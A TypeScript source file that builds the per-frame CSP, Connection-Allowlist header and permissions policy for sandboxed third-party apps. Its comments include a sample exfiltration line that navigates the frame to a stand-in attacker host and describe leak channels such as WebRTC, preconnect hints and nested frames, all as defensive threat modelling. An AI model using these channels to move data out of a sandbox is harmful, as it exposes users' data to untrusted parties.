/**
 * The **M3 (stranger-app) per-frame Content-Security-Policy** — the CSP half of
 * the `UI_AS_APPS_SPEC §G1a` egress containment (`TRUST_MODES_SPEC §6`, roadmap
 * R3-234; the sandbox-flag half shipped in R3-195).
 *
 * WHY IT LIVES HERE (and not in the host): the app runs *inside this document*
 * — the bundler evaluates the app's code in its own frame — so the only place a
 * per-frame CSP can be attached is the frame's own document. The host picks the
 * stance and therefore picks the document: an M3 frame is pointed at
 * `m3.html` (this policy, carried as a `<meta http-equiv>`), every other stance
 * keeps `index.html` (no CSP at all — M0–M2 must stay byte-identical, value 3).
 * The `<meta>` delivery is deliberate: Firebase-Hosting headers are prod-only, so
 * a header-only policy would be unverifiable on `local.immediately.run`. The
 * hosting header in `firebase.json` reinforces it in prod, it does not replace it.
 *
 * WHAT IT CONTAINS: the **bulk/streaming** egress channels a browser hands a
 * stranger's app for free — `fetch`/XHR/WebSocket/beacon (`connect-src`), pixel
 * exfil (`img-src`/`media-src`/`font-src`), native form POST (`form-action`),
 * and nested-frame GETs (`frame-src`).
 *
 * WHAT THE CSP DOES NOT CONTAIN (§G1a / TRUST_MODES §6):
 *  - **WebRTC**. `connect-src` does not govern it, and Chromium 159 ignores
 *    `webrtc 'block'`, so that directive would only look like protection.
 *  - frame **self-navigation** (`location = "https://attacker/?d=x"`, finding
 *    C1): `navigate-to` was dropped from CSP3.
 *
 * WHAT CLOSES THOSE TWO, AND WHERE:
 *  - the `Connection-Allowlist` response header (`buildM3ConnectionAllowlist`)
 *    stops both, on every document of the hardened origin and on the `blob:`,
 *    `data:` and `srcdoc` pages they open. Chromium has it from version 152. No
 *    other browser is known to have it, and there self-navigation stays open as
 *    the browser-parity floor.
 *  - the header doesn't cover the addresses it lists. The frame may move to one, or
 *    through its redirect to any other address, and a page there has none of these
 *    policies. Only the `frame-src` of the page that embeds the frame can refuse
 *    that. So a host must never list an address of `M3_CONNECT_SOURCES` in its
 *    `frame-src` or `child-src`, nor a wildcard that covers one.
 *  - the stub in `m3.html` replaces `RTCPeerConnection` so that an app gets an
 *    error that names the reason. On its own it is not a boundary: a `blob:` page
 *    or a `srcdoc` child frame has a fresh constructor.
 *  - in the built `m3.html`, `scripts/harden-m3-document.mjs` narrows `script-src`
 *    to this build's own scripts, so such a page can't run the app's script. With
 *    the stub, that closes WebRTC in a browser without the header. The page may
 *    still load the bundler, which refuses to start there (`servedDocumentGuard.ts`).
 *  - `index.html` starts the same bundler with neither the stub nor that `script-src`.
 *    The `-m3` site redirects to `m3.html` instead of serving it, so an app that moves
 *    its frame there while the host reloads it starts in the hardened document.
 *
 * The header has no `<meta>` form, and a dev server serves `src/m3.html` as it is.
 * So `local.immediately.run` has the stub, but neither of the other two.
 *
 * The second script of `m3.html` works where neither of those does. It takes away every
 * other name of WebRTC, and in an unattended run it removes nested frames, which
 * `frame-src 'none'` does not refuse when `srcdoc` or a `javascript:` URL makes them. That is
 * a script working against a job that shares its page, not a boundary: reviews have bypassed
 * it more than once, and the next DOM method that makes a shadow tree may do so again. Running
 * the job in a Worker, which has no DOM, is the fix.
 *
 * Connection hints are open only in a browser without the header. There a page can insert
 * `<link rel="preconnect">`, which no directive governs, and data can leave in the host name.
 * With the header, Chrome 159 opened no such connection (`dns-prefetch` was not tried). Chrome
 * was launched directly for that: under Playwright's default launch even a page with no policy
 * did not connect, so a drill there passes without showing anything.
 *
 * ### The `connect-src 'none'` deviation (the R3-234 architectural finding)
 *
 * `§G1a` and `TRUST_MODES §6` write the M3 policy as `connect-src 'none'`. That
 * is not deliverable as written, and shipping it verbatim would break every M3
 * app rather than contain it: the app shares a document with the **bundler**, so
 * `connect-src` governs the bundler's own module loading too.
 *
 * Of the bundler's network paths, the *immutable* ones (`/package/`, unpkg,
 * the self-hosted SDK `/v/`) are already forwarded to the parent over the
 * `MessagePort` (`utils/fetch.ts` `fetchViaParent`), and a `MessagePort` is not
 * CSP-governed — those are genuinely free. But **dependency resolution is not**:
 * `/dep_tree/<payload>` resolves semver ranges, so it is deliberately excluded
 * from the immutable-fetch allowlist on both ends and is issued as a direct
 * `fetch` from this document. So is the esm.sh fallback. `connect-src 'none'`
 * would therefore break any M3 app that declares a dependency.
 *
 * The resolution is the one the roadmap item names: allowlist **exactly the
 * bundler's own module origins**, path-scoped where the endpoints allow it, and
 * nothing else. The residual is the same one `HOST_ORIGIN_HARDENING §2.1`
 * already books for the host document — these are generic content hosts, so
 * `connect-src` *constrains* egress, it does not *prevent* it — but it is much
 * narrower here: an M3 app can only issue GETs to four third-party module hosts
 * whose logs the app's author cannot read. Bulk exfil to an
 * **attacker-controlled** endpoint is blocked, which is the §G1a claim.
 *
 * The forward path to a literal `'none'` is `PRETRANSPILED_ARTIFACTS_SPEC`
 * (fewer CDN round-trips) plus moving `/dep_tree/` behind a parent-mediated
 * protocol; both are out of this item's scope (the second lives in the sandpack
 * fork, not here).
 */

/**
 * Every origin (path-scoped where the endpoint allows it) this document must be
 * able to reach with a direct `fetch` for an app to boot.
 *
 * KEEP IN SYNC WITH THE CODE THAT FETCHES THEM — `m3Csp.test.ts` asserts this,
 * reading the constants out of the modules themselves rather than restating
 * them, so a changed CDN root fails the suite instead of silently breaking
 * every M3 app in production.
 *
 * A new host here must also stay out of the host page's `frame-src`: see "What
 * closes those two" above.
 */
export const M3_CONNECT_SOURCES: readonly string[] = [
  // This document's own origin: the error overlay re-fetches sources and source
  // maps relative to the frame (`error-listener/`). Serving our own static
  // assets to ourselves is not an exfil channel.
  "'self'",
  // Blob/data URLs the bundler mints for app assets and workers.
  'blob:',
  'data:',
  // Dependency resolution (`module-cdn.ts` `fetchManifest`) — NOT parent-mediated,
  // because a `/dep_tree/` response changes as new versions publish.
  'https://sandpack-cdn-staging.blazingly.io/dep_tree/',
  // Exact-versioned package bundles (`module-cdn.ts` `fetchModule`). Normally
  // served through the parent's immutable-fetch bridge; this entry keeps the
  // documented direct-fetch fallback working when the bridge is unavailable.
  'https://sandpack-cdn-staging.blazingly.io/package/',
  // Registry file reads (`FileSystem/RegistryFS.ts`) — same bridge, same fallback.
  'https://unpkg.com/',
  // The npm tarball of `core-js`, which loads whole (`module-registry/pinnedPackage.ts`).
  'https://registry.npmjs.org/core-js/-/',
  // The esm.sh fallback for packages the primary CDN cannot resolve
  // (`module-registry/esm-fallback.ts`). Always a direct fetch.
  'https://esm.sh/',
  // The self-hosted, versioned SDK builds (`bundler.ts` SELF_HOST_BASES).
  'https://immediately-run.github.io/immediately-run-sdk/',
];

/**
 * The M3 policy, directive by directive.
 *
 * `default-src 'none'` is the §G1a baseline; every directive below it exists
 * because the *bundler* — not the app — needs it. Note that `script-src` is
 * permissive here (`'unsafe-eval'` for evaluating the app's transpiled modules,
 * `'unsafe-inline'` for parcel's emitted import map): this policy is an **egress**
 * control, not a code-execution control. An M3 app is supposed to run its own code;
 * §G1a's promise is that it cannot ship what it sees anywhere. The hosting header
 * keeps this list, because the import map changes with every build. The `<meta>` of
 * the built document replaces it with a stricter one.
 */
export const M3_CSP_DIRECTIVES: ReadonlyArray<readonly [string, readonly string[]]> = [
  ['default-src', ["'none'"]],
  ['script-src', ["'self'", "'unsafe-inline'", "'unsafe-eval'", 'blob:', 'data:']],
  ['worker-src', ["'self'", 'blob:']],
  ['style-src', ["'self'", "'unsafe-inline'", 'blob:', 'data:']],
  ['img-src', ["'self'", 'blob:', 'data:']],
  ['media-src', ["'self'", 'blob:', 'data:']],
  ['font-src', ["'self'", 'blob:', 'data:']],
  ['connect-src', M3_CONNECT_SOURCES],
  ['frame-src', ["'none'"]],
  ['child-src', ["'none'"]],
  ['object-src', ["'none'"]],
  ['base-uri', ["'none'"]],
  ['form-action', ["'none'"]],
];

/** The serialized policy, as it appears in `m3.html` and in the prod header. */
export const buildM3Csp = (): string =>
  M3_CSP_DIRECTIVES.map(([name, sources]) => `${name} ${sources.join(' ')}`).join('; ');

/** One `M3_CONNECT_SOURCES` entry as a `Connection-Allowlist` item, or null if it needs none. */
const toAllowlistItem = (source: string): string | null => {
  if (source === "'self'") return 'response-origin';
  // Neither leaves the browser, and both keep working without an entry.
  if (source === 'blob:' || source === 'data:') return null;
  // An item is a URL pattern, where a CSP source is a prefix.
  if (source.startsWith('https://')) return `"${source}*"`;
  throw new Error(`no Connection-Allowlist form for the connect-src source ${source}`);
};

/**
 * The `Connection-Allowlist` header of the M3 documents: the addresses of
 * `connect-src`, for every kind of connection the frame can open, WebRTC and
 * navigation included.
 *
 * - `redirects=allow`: the default refuses every redirect, even to a listed
 *   address, and esm.sh and unpkg redirect version ranges. For a fetch, CSP still
 *   refuses a redirect to an address that is not listed. For a navigation, only the
 *   embedding page's `frame-src` does.
 * - `webrtc` is not mentioned, because the default blocks it and `webrtc=allow`
 *   reopens the leak.
 */
export const buildM3ConnectionAllowlist = (sources: readonly string[] = M3_CONNECT_SOURCES): string => {
  const items = sources.map(toAllowlistItem).filter((item) => item !== null);
  return `(${items.join(' ')});redirects=allow`;
};

/**
 * The `Permissions-Policy` served alongside the M3 document (prod header only —
 * `Permissions-Policy` has no `<meta>` form). Defence in depth: R3-195 already
 * emits the M3 iframe with an EMPTY `allow` attribute, which is what actually
 * denies these features; this makes the document deny them on its own too.
 */
export const M3_PERMISSIONS_POLICY = 'camera=(), microphone=(), geolocation=(), display-capture=(), midi=(), usb=()';
